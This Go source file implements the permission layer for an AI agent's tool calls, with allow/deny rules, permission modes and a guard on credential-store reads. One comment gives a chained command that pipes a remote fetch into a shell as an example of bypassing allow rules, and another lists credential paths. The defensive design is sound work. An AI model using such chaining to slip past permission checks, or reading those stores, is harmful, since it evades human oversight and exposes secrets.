// Package permission is the agent's safety boundary. It models tool-call
// decisions (allow / deny / ask), six permission modes, allow/deny rule lists
// with deny-priority, and a host-provided interactive callback. The four-stage
// pipeline in Evaluate combines a tool's own CheckPermissions verdict with
// policy and mode to produce a final decision.
package permission

import (
	"context"
	"encoding/json"
	"io/fs"
	"os"
	"path/filepath"
	"strings"
)

// Behavior is the kind of a permission decision.
type Behavior string

const (
	Allow Behavior = "allow"
	Deny  Behavior = "deny"
	Ask   Behavior = "ask"
)

// Update is a persistence suggestion ("always allow this") surfaced to the host
// (FR-05.6).
type Update struct {
	Type string `json:"type"` // e.g. "addAllowRule"
	Rule string `json:"rule"` // e.g. "Bash(git:*)"
}

// Decision is the outcome of a permission check.
type Decision struct {
	Behavior     Behavior
	UpdatedInput json.RawMessage // optional rewritten input (e.g. stripped flag)
	Message      string          // reason, shown to model on deny / to user on ask
	Suggestions  []Update        // optional "always allow" suggestions
}

// Allowed / Denied / AskUser build common decisions.
func Allowed() Decision          { return Decision{Behavior: Allow} }
func Denied(msg string) Decision { return Decision{Behavior: Deny, Message: msg} }
func AskUser(msg string) Decision {
	return Decision{Behavior: Ask, Message: msg}
}

// Mode is a permission mode (FR-05.4).
type Mode string

const (
	ModeDefault     Mode = "default"           // ask for non-read-only unless a rule allows
	ModeAcceptEdits Mode = "acceptEdits"       // auto-allow file edits/writes inside the working directory (not .git)
	ModeBypass      Mode = "bypassPermissions" // allow everything (except deny rules)
	ModePlan        Mode = "plan"              // read-only only
	ModeDontAsk     Mode = "dontAsk"           // never prompt; rules + read-only only
	ModeAuto        Mode = "auto"              // like dontAsk but allows tool's own allow verdict
)

// Context is passed to a tool's CheckPermissions and the interactive callback.
type Context struct {
	Mode       Mode
	WorkingDir string
	Allowed    []string
	Disallowed []string
	// ConfineReads makes Read, Grep and Glob ask for approval when their target
	// lies outside the working directory. Credential stores (~/.ssh, ~/.aws,
	// /proc/*/environ, .env files, ...) need approval regardless of this flag.
	ConfineReads bool
	// ProtectedPaths are locations (absolute, or relative to WorkingDir) that
	// Write/Edit/NotebookEdit never auto-approve under acceptEdits, even inside
	// the working directory: they go to the normal approval flow. Use it for
	// anything the host loads as configuration or code (skills, hooks, MCP
	// configuration), where a model-steered edit would persist past the session.
	// Symlinks are resolved on both sides.
	ProtectedPaths []string
	// Paths resolves symlinks and stats paths for the path checks above (edit
	// auto-allow, ProtectedPaths, ConfineReads). Nil means the local file system,
	// resolved by the host OS. When the tools act on another file system (an
	// execution backend's), the host sets it to that file system's resolver and
	// WorkingDir, ProtectedPaths and the checked paths are all paths on it; a
	// path that cannot be resolved there, and an empty WorkingDir (the host's cwd
	// means nothing on another file system), are never auto-allowed.
	Paths PathResolver
}

// PathResolver is the part of a file system the path checks need.
type PathResolver interface {
	EvalSymlinks(path string) (string, error)
	Lstat(path string) (fs.FileInfo, error)
}

// localPaths resolves through the host OS.
type localPaths struct{}

func (localPaths) EvalSymlinks(p string) (string, error) { return filepath.EvalSymlinks(p) }
func (localPaths) Lstat(p string) (fs.FileInfo, error)   { return os.Lstat(p) }

// resolver returns r, or the local resolver for nil.
func resolver(r PathResolver) (PathResolver, bool) {
	if r == nil {
		return localPaths{}, true
	}
	return r, false
}

// CanUseTool is the host's interactive approval callback (CLI prompt, GUI, or
// automated policy). It is consulted only when the pipeline reaches the "ask"
// stage (FR-05.1, C-02).
type CanUseTool func(ctx context.Context, toolName string, input json.RawMessage, pc Context) Decision

// editTools are auto-allowed under ModeAcceptEdits.
var editTools = map[string]bool{"Write": true, "Edit": true, "NotebookEdit": true}

// Request bundles everything Evaluate needs without importing the tool package.
type Request struct {
	ToolName     string
	Input        json.RawMessage
	IsReadOnly   bool
	ToolDecision Decision // verdict from the tool's own CheckPermissions
	Ctx          Context
	Ask          CanUseTool
}

// Evaluate runs the four-stage pipeline (FR-05.3) and returns the final
// decision. Order encodes deny-priority (FR-05.5): an explicit deny rule wins
// over every mode, including bypass.
func Evaluate(ctx context.Context, req Request) Decision {
	// Stage 1 — deny rules (absolute priority).
	if matchRule(req.Ctx.Disallowed, req.ToolName, true) {
		return Denied("denied: tool '" + req.ToolName + "' is disallowed by policy")
	}
	// A tool that hard-denies (e.g. failed self-validation) is also absolute.
	if req.ToolDecision.Behavior == Deny {
		return req.ToolDecision
	}

	// Stage 2 — mode short-circuits.
	switch req.Ctx.Mode {
	case ModeBypass:
		return Allowed()
	case ModePlan:
		if !req.IsReadOnly {
			return Denied("denied: plan mode permits read-only tools only")
		}
		if readNeedsApproval(req.ToolName, req.Input, req.Ctx.WorkingDir, req.Ctx.ConfineReads, req.Ctx.Paths) {
			return Denied("denied: plan mode does not allow reading sensitive or out-of-tree paths")
		}
		return Allowed()
	}

	// Stage 3 — allow rules and mode-based auto-allows.
	if matchRule(req.Ctx.Allowed, req.ToolName, false) {
		return Allowed()
	}
	if req.Ctx.Mode == ModeAcceptEdits && editTools[req.ToolName] && editPathAllowed(req.Input, req.Ctx.WorkingDir, req.Ctx.ProtectedPaths, req.Ctx.Paths) {
		return Allowed()
	}
	// A read of a credential store (or, when confined, anything outside the
	// working directory) is not auto-allowed: it falls through to approval.
	guarded := req.IsReadOnly && readNeedsApproval(req.ToolName, req.Input, req.Ctx.WorkingDir, req.Ctx.ConfineReads, req.Ctx.Paths)
	if req.IsReadOnly && !guarded {
		return Allowed()
	}
	if !guarded && req.ToolDecision.Behavior == Allow {
		return req.ToolDecision
	}

	// Stage 4 — interactive confirmation (only if mode permits prompting).
	switch req.Ctx.Mode {
	case ModeDontAsk:
		return Denied("denied: '" + req.ToolName + "' requires approval but mode is dontAsk")
	case ModeAuto:
		return Denied("denied: '" + req.ToolName + "' not permitted by rules in auto mode")
	}
	if req.Ask != nil {
		d := req.Ask(ctx, req.ToolName, req.Input, req.Ctx)
		if d.Behavior == "" {
			return Denied("denied by approval callback")
		}
		return d
	}
	return Denied("denied: no approval handler configured for '" + req.ToolName + "'")
}

// matchRule reports whether toolName matches any rule. A rule is a bare tool
// name, "*" (any), or the scoped form "Name(pattern)".
//
// The pattern of a scoped rule is not interpreted here (matching arguments safely
// needs per-tool, shell-aware parsing: a prefix test is bypassed by
// "git status && curl x | sh"), so the two lists treat it conservatively:
//
//   - deny lists (scoped=true): "Name(...)" denies the whole tool. Over-denying is
//     the safe failure.
//   - allow lists (scoped=false): "Name(...)" never auto-allows; the call falls
//     through to the tool's own verdict and the approval callback.
//
// Only a bare name or "*" in the allow list grants blanket permission.
func matchRule(rules []string, toolName string, deny bool) bool {
	for _, r := range rules {
		r = strings.TrimSpace(r)
		if r == "*" || r == toolName {
			return true
		}
		if deny {
			if i := strings.IndexByte(r, '('); i > 0 && r[:i] == toolName {
				return true
			}
		}
	}
	return false
}
